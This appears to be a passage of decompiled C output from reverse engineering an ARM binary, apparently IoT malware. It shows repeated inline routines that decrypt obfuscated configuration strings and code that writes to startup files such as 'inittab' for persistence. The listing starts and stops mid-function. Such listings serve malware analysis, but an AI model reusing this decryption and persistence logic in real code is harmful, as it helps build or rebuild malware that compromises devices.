          *pbVar18 = *pbVar18 ^ (byte)(uVar15 >> 4) ^
                     ((byte)((abStack_128
                              [(uint)abStack_128[(byte)(cVar10 + bVar9)] + (uint)abStack_128[sVar1]
                               & 0xff] ^ uVar17) << 3) | (byte)(uVar15 >> 5));
          pbVar18 = pbVar18 + 1;
          uVar15 = uVar17;
        } while (uVar4 != 0);
      }
      *(undefined1 *)(iVar5 + 0x10e) = 0;
    }
    piVar7 = (int *)FUN_0005211c(*(undefined4 *)(iVar5 + 0x108),&DAT_00014e9b);
    if (piVar7 == (int *)0x0) goto LAB_0004811c;
    iVar5 = piVar7[1];
    if (0 < iVar5) goto code_r0x00048334;
    goto LAB_00048108;
  }
  goto LAB_0004811c;
code_r0x00048334:
  iVar6 = *piVar7;
  iVar20 = 0;
  while( true ) {
    iVar14 = *(int *)(iVar6 + iVar20 * 4);
    uVar4 = FUN_000621e4(iVar14);
    if (uVar4 <= uVar19) break;
LAB_00048350:
    iVar20 = iVar20 + 1;
    if (iVar20 == iVar5) goto LAB_000483d4;
  }
  uVar17 = 0;
  uVar15 = extraout_r2;
  puVar11 = local_1238;
  while( true ) {
    uVar16 = 0;
    if (uVar4 != 0) {
      while( true ) {
        uVar13 = (uint)*(byte *)(iVar14 + uVar16);
        if (uVar13 != 0x3f) {
          uVar15 = (uint)(byte)puVar11[uVar16];
        }
        if (uVar13 != 0x3f && uVar15 != uVar13) break;
        uVar16 = uVar16 + 1;
        if (uVar4 == uVar16) goto LAB_00048344;
      }
    }
    if (uVar16 == uVar4) break;
    uVar17 = uVar17 + 1;
    puVar11 = puVar11 + 1;
    if (uVar19 - uVar4 < uVar17) goto LAB_00048350;
  }
LAB_00048344:
  if ((int)(uVar17 + uVar4) < 1) goto LAB_00048350;
  iVar6 = 0;
  do {
    if (*(int *)(*piVar7 + iVar6 * 4) != 0) {
      thunk_FUN_0005b784();
      iVar5 = piVar7[1];
      *(undefined4 *)(*piVar7 + iVar6 * 4) = 0;
    }
    iVar6 = iVar6 + 1;
  } while (iVar6 < iVar5);
  if (*piVar7 != 0) {
    thunk_FUN_0005b784();
  }
  thunk_FUN_0005b784(piVar7);
  FUN_0005e5dc(iVar8);
  goto LAB_00048134;
LAB_000483d4:
  if (0 < iVar5) {
    iVar6 = 0;
    do {
      if (*(int *)(*piVar7 + iVar6 * 4) != 0) {
        thunk_FUN_0005b784();
        iVar5 = piVar7[1];
        *(undefined4 *)(*piVar7 + iVar6 * 4) = 0;
      }
      iVar6 = iVar6 + 1;
    } while (iVar6 < iVar5);
  }
LAB_00048108:
  if (*piVar7 != 0) {
    thunk_FUN_0005b784();
  }
  thunk_FUN_0005b784(piVar7);
LAB_0004811c:
  piVar7 = (int *)thunk_FUN_0005c234(8);
  *piVar7 = iVar8;
  piVar7[1] = (int)DAT_00087244;
  DAT_00087244 = piVar7;
  goto LAB_00048134;
}


// ---------------------------------------------------------
// Function: FUN_000484a4 @ 000484a4
// ---------------------------------------------------------

void FUN_000484a4(void)

{
  int iVar1;
  bool bVar2;
  undefined8 uVar3;
  
  DAT_00083bf4 = FUN_0005df3c();
  if (DAT_00083bf4 == 0) {
    FUN_00047f6c();
    iVar1 = FUN_00063928();
    while (iVar1 != 1) {
      uVar3 = FUN_00063720();
      iVar1 = (int)((ulonglong)uVar3 >> 0x20);
      bVar2 = DAT_000872a0 < (uint)uVar3;
      if ((int)(DAT_000872a4 - (iVar1 + (uint)bVar2)) < 0 !=
          (SBORROW4(DAT_000872a4,iVar1) != SBORROW4(DAT_000872a4 - iVar1,(uint)bVar2))) {
        FUN_00047f6c();
      }
      FUN_00063a98(250000);
      iVar1 = FUN_00063928();
    }
    FUN_0005b1f4(0);
    FUN_00060e90();
    software_interrupt(0);
    do {
      software_interrupt(0);
    } while( true );
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00048514 @ 00048514
// ---------------------------------------------------------

void FUN_00048514(void)

{
  if (DAT_00083bf4 == -1) {
    return;
  }
  FUN_0005e5dc();
  DAT_00083bf4 = 0xffffffff;
  return;
}


// ---------------------------------------------------------
// Function: FUN_0004853c @ 0004853c
// ---------------------------------------------------------

void FUN_0004853c(void)

{
  short sVar1;
  byte bVar2;
  uint uVar3;
  uint uVar4;
  undefined4 *puVar5;
  undefined1 *puVar6;
  int *piVar7;
  int iVar8;
  int iVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  byte bVar13;
  char *pcVar14;
  undefined4 uVar15;
  char cVar16;
  int iVar17;
  int iVar18;
  byte bVar19;
  bool bVar20;
  uint uVar21;
  ushort *puVar22;
  byte *pbVar23;
  byte *pbVar24;
  uint uVar25;
  byte local_22f0 [4096];
  undefined1 auStack_12f0 [16];
  uint local_12e0;
  undefined1 local_1258 [2];
  undefined2 local_1256;
  byte abStack_238 [272];
  byte abStack_128 [260];
  
  iVar17 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x9e) != '\0') {
    FUN_00039b20(local_1258);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x9c);
    pbVar23 = *(byte **)(iVar17 + 0x98);
    FUN_00036ff0(local_22f0,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = local_22f0[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = local_22f0[sVar1];
        local_22f0[iVar12] = local_22f0[bVar13];
        cVar16 = bVar2 + cVar16;
        local_22f0[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar3 = uVar4;
        uVar25 = uVar25 - 1;
        uVar4 = local_22f0
                [(uint)local_22f0[(byte)(cVar16 + bVar13)] + (uint)local_22f0[sVar1] & 0xff] ^ uVar3
        ;
        uVar10 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar10 >> 5));
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x9e) = 0;
  }
  iVar12 = FUN_000639f8(*(undefined4 *)(iVar17 + 0x98),local_22f0,0xfff);
  iVar17 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x9e) == '\0') {
    FUN_00039b20(local_1258);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x9c);
    pbVar23 = *(byte **)(iVar17 + 0x98);
    FUN_00036ff0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar8 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar8 = (iVar8 + 1) % 0x100;
        bVar19 = abStack_238[iVar8];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar8 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar8] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar3 = uVar4;
        uVar25 = uVar25 - 1;
        uVar4 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar3;
        uVar10 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar10 >> 5));
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x9e) = 1;
  }
  if ((iVar12 - 0x1000U < 0xfffff001) || (local_22f0[iVar12] = 0, local_22f0[0] != 0x2f)) {
    return;
  }
  puVar5 = (undefined4 *)thunk_FUN_0005c234(0xc);
  if (puVar5 != (undefined4 *)0x0) {
    *puVar5 = 0;
    puVar5[1] = 0;
    puVar5[2] = 0;
    puVar6 = (undefined1 *)thunk_FUN_0005c234(1);
    if (puVar6 != (undefined1 *)0x0) {
      *puVar5 = puVar6;
      *puVar6 = 5;
      puVar5[2] = 1;
    }
  }
  piVar7 = (int *)FUN_0003a068(0x33);
  iVar17 = DAT_0008723c;
  if (piVar7 == (int *)0x0) {
    bVar13 = 0;
  }
  else {
    if (*(char *)(DAT_0008723c + 0x1c6) != '\0') {
      FUN_00039b20(local_1258);
      pbVar23 = *(byte **)(iVar17 + 0x1c0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1c4);
      FUN_00036ff0(abStack_238,local_1258,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_238[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_238[sVar1];
          abStack_238[iVar12] = abStack_238[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_238[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar3 = abStack_238
                  [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                  uVar4;
          uVar25 = uVar25 - 1;
          uVar10 = uVar3 & 0xff;
          *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar23 = pbVar23 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1c6) = 0;
    }
    FUN_0005ea00(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1c0),local_22f0);
    iVar17 = DAT_0008723c;
    if (*(char *)(DAT_0008723c + 0x1c6) == '\0') {
      FUN_00039b20(abStack_238);
      pbVar23 = *(byte **)(iVar17 + 0x1c0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1c4);
      FUN_00036ff0(abStack_128,abStack_238,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_128[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar12] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar3 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar4;
          uVar25 = uVar25 - 1;
          uVar10 = uVar3 & 0xff;
          *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar23 = pbVar23 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1c6) = 1;
      if (piVar7[1] < 1) goto LAB_00048bd4;
LAB_00048998:
      iVar17 = 0;
      bVar19 = 0;
      do {
        pcVar14 = *(char **)(*piVar7 + iVar17 * 4);
        bVar13 = bVar19;
        if ((pcVar14 != (char *)0x0) && (*pcVar14 != '\0')) {
          iVar12 = FUN_0004a9f4(pcVar14,local_22f0);
          bVar13 = 1;
          if (iVar12 == 0) {
            iVar12 = FUN_0005b27c(pcVar14,0x441,0x1a4);
            if (iVar12 == -1) {
              bVar20 = false;
            }
            else {
              iVar8 = FUN_000621e4(local_1258);
              if (iVar8 == 0) {
                bVar20 = true;
              }
              else {
                iVar9 = FUN_00063ae8(iVar12,local_1258,iVar8);
                bVar20 = iVar9 == iVar8;
              }
              FUN_00063784(iVar12);
            }
            bVar13 = bVar20 | bVar19;
          }
        }
        iVar12 = piVar7[1];
        iVar17 = iVar17 + 1;
        bVar19 = bVar13;
      } while (iVar17 < iVar12);
      if (0 < iVar12) {
        iVar17 = 0;
        do {
          if (*(int *)(*piVar7 + iVar17 * 4) != 0) {
            thunk_FUN_0005b784();
            iVar12 = piVar7[1];
            *(undefined4 *)(*piVar7 + iVar17 * 4) = 0;
          }
          iVar17 = iVar17 + 1;
        } while (iVar17 < iVar12);
      }
    }
    else {
      if (0 < piVar7[1]) goto LAB_00048998;
LAB_00048bd4:
      bVar13 = 0;
    }
    if (*piVar7 != 0) {
      thunk_FUN_0005b784();
    }
    thunk_FUN_0005b784(piVar7);
  }
  FUN_0004aa9c(puVar5,&DAT_00012e47,bVar13);
  iVar17 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x1ae) != '\0') {
    FUN_00039b20(local_1258);
    pbVar23 = *(byte **)(iVar17 + 0x1a8);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x1ac);
    FUN_00036ff0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar3 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar4;
        uVar10 = uVar3 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
        uVar3 = uVar4;
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1ae) = 0;
  }
  pbVar23 = *(byte **)(iVar17 + 0x1a8);
  FUN_00039b20(local_1258);
  uVar25 = (uint)*(ushort *)(iVar17 + 0x1ac);
  FUN_00036ff0(abStack_238,local_1258,0x100);
  if (uVar25 != 0) {
    iVar12 = 0;
    bVar13 = 0;
    cVar16 = '\0';
    pbVar24 = pbVar23;
    uVar3 = 1;
    do {
      iVar12 = (iVar12 + 1) % 0x100;
      bVar19 = abStack_238[iVar12];
      bVar13 = bVar19 + bVar13;
      sVar1 = (short)iVar12 + (ushort)bVar13;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar2 = abStack_238[sVar1];
      abStack_238[iVar12] = abStack_238[bVar13];
      cVar16 = bVar2 + cVar16;
      abStack_238[bVar13] = bVar19;
      uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar3) {
        uVar4 = uVar3 >> 0x1f | uVar3 << 1;
      }
      uVar25 = uVar25 - 1;
      uVar3 = abStack_238
              [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^ uVar4
      ;
      uVar10 = uVar3 & 0xff;
      *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
      pbVar24 = pbVar24 + 1;
      uVar3 = uVar4;
    } while (uVar25 != 0);
  }
  bVar20 = true;
  *(undefined1 *)(iVar17 + 0x1ae) = 1;
  iVar12 = FUN_0004a9f4(pbVar23,local_22f0);
  iVar17 = DAT_0008723c;
  if (iVar12 == 0) {
    if (*(char *)(DAT_0008723c + 0x1ce) != '\0') {
      FUN_00039b20(local_1258);
      pbVar24 = *(byte **)(iVar17 + 0x1c8);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1cc);
      FUN_00036ff0(abStack_238,local_1258,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_238[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_238[sVar1];
          abStack_238[iVar12] = abStack_238[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_238[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_238
                  [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1ce) = 0;
    }
    FUN_0005ea00(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1c8),local_22f0);
    iVar17 = DAT_0008723c;
    if (*(char *)(DAT_0008723c + 0x1ce) == '\0') {
      FUN_00039b20(abStack_238);
      pbVar24 = *(byte **)(iVar17 + 0x1c8);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1cc);
      FUN_00036ff0(abStack_128,abStack_238,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_128[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar12] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1ce) = 1;
    }
    iVar17 = FUN_0005b27c(pbVar23,0x441,0x1a4);
    if (iVar17 == -1) {
      bVar20 = false;
    }
    else {
      iVar12 = FUN_000621e4(local_1258);
      if (iVar12 == 0) {
        bVar20 = true;
      }
      else {
        iVar8 = FUN_00063ae8(iVar17,local_1258,iVar12);
        bVar20 = iVar8 == iVar12;
      }
      FUN_00063784(iVar17);
    }
  }
  FUN_0004aa9c(puVar5,"inittab",bVar20);
  iVar17 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x1a6) != '\0') {
    FUN_00039b20(local_1258);
    pbVar23 = *(byte **)(iVar17 + 0x1a0);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x1a4);
    FUN_00036ff0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar3 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar4;
        uVar10 = uVar3 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
        uVar3 = uVar4;
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1a6) = 0;
  }
  pbVar23 = *(byte **)(iVar17 + 0x1a0);
  FUN_00039b20(local_1258);
  uVar25 = (uint)*(ushort *)(iVar17 + 0x1a4);
  FUN_00036ff0(abStack_238,local_1258,0x100);
  if (uVar25 != 0) {
    iVar12 = 0;
    bVar13 = 0;
    cVar16 = '\0';
    pbVar24 = pbVar23;
    uVar3 = 1;
    do {
      iVar12 = (iVar12 + 1) % 0x100;
      bVar19 = abStack_238[iVar12];
      bVar13 = bVar19 + bVar13;
      sVar1 = (short)iVar12 + (ushort)bVar13;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar2 = abStack_238[sVar1];
      abStack_238[iVar12] = abStack_238[bVar13];
      cVar16 = bVar2 + cVar16;
      abStack_238[bVar13] = bVar19;
      uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar3) {
        uVar4 = uVar3 >> 0x1f | uVar3 << 1;
      }
      uVar25 = uVar25 - 1;
      uVar3 = abStack_238
              [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^ uVar4
      ;
      uVar10 = uVar3 & 0xff;
      *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
      pbVar24 = pbVar24 + 1;
      uVar3 = uVar4;
    } while (uVar25 != 0);
  }
  bVar20 = true;
  *(undefined1 *)(iVar17 + 0x1a6) = 1;
  iVar17 = FUN_0004a9f4(pbVar23,local_22f0);
  if (iVar17 != 0) goto LAB_00049a2c;
  iVar12 = FUN_0005e6ec(pbVar23,auStack_12f0);
  iVar17 = DAT_0008723c;
  uVar25 = local_12e0 & 0xfff;
  if (iVar12 != 0) {
    uVar25 = 0x1ed;
  }
  if (*(char *)(DAT_0008723c + 0x1d6) != '\0') {
    FUN_00039b20(local_1258);
    pbVar24 = *(byte **)(iVar17 + 0x1d0);
    uVar3 = (uint)*(ushort *)(iVar17 + 0x1d4);
    FUN_00036ff0(abStack_238,local_1258,0x100);
    if (uVar3 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar4 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar10 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar10 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar3 = uVar3 - 1;
        uVar4 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar10;
        uVar21 = uVar4 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar21 >> 5));
        uVar4 = uVar10;
        pbVar24 = pbVar24 + 1;
      } while (uVar3 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1d6) = 0;
  }
  FUN_0005ea00(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1d0),local_22f0);
  iVar17 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x1d6) == '\0') {
    FUN_00039b20(abStack_238);
    pbVar24 = *(byte **)(iVar17 + 0x1d0);
    uVar3 = (uint)*(ushort *)(iVar17 + 0x1d4);
    FUN_00036ff0(abStack_128,abStack_238,0x100);
    if (uVar3 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar4 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_128[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_128[sVar1];
        abStack_128[iVar12] = abStack_128[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_128[bVar13] = bVar19;
        uVar10 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar10 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar3 = uVar3 - 1;
        uVar4 = abStack_128
                [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar10;
        uVar21 = uVar4 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar21 >> 5));
        uVar4 = uVar10;
        pbVar24 = pbVar24 + 1;
      } while (uVar3 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1d6) = 1;
  }
  bVar20 = false;
  iVar17 = FUN_0005b27c(pbVar23,0);
  if (iVar17 == -1) {
LAB_000499c8:
    iVar17 = FUN_0005b27c(pbVar23,0x441,0x1a4);
    if (iVar17 != -1) {
LAB_000499e0:
      iVar12 = FUN_000621e4(local_1258);
      if (iVar12 == 0) {
        bVar20 = true;
      }
      else {
        iVar8 = FUN_00063ae8(iVar17,local_1258,iVar12);
        bVar20 = iVar8 == iVar12;
      }
      FUN_00063784(iVar17);
    }
  }
  else {
    iVar12 = thunk_FUN_0005c234(0x2001);
    if (iVar12 == 0) {
      FUN_00063784(iVar17);
      goto LAB_000499c8;
    }
    iVar8 = FUN_000639c4(iVar17,iVar12,0x2000);
    FUN_00063784(iVar17);
    if (iVar8 == -1 || iVar8 + 1 < 0 != SCARRY4(iVar8,1)) {
      thunk_FUN_0005b784(iVar12);
      goto LAB_000499c8;
    }
    *(undefined1 *)(iVar12 + iVar8) = 0;
    iVar17 = DAT_0008723c;
    if (*(char *)(DAT_0008723c + 0x1e6) != '\0') {
      FUN_00039b20(abStack_238);
      pbVar24 = *(byte **)(iVar17 + 0x1e0);
      uVar3 = (uint)*(ushort *)(iVar17 + 0x1e4);
      FUN_00036ff0(abStack_128,abStack_238,0x100);
      if (uVar3 != 0) {
        iVar9 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar4 = 1;
        do {
          iVar9 = (iVar9 + 1) % 0x100;
          bVar19 = abStack_128[iVar9];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar9 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar9] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar10 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar4) {
            uVar10 = uVar4 >> 0x1f | uVar4 << 1;
          }
          uVar3 = uVar3 - 1;
          uVar4 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar10;
          uVar21 = uVar4 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar21 >> 5));
          uVar4 = uVar10;
          pbVar24 = pbVar24 + 1;
        } while (uVar3 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1e6) = 0;
    }
    pbVar24 = *(byte **)(iVar17 + 0x1e0);
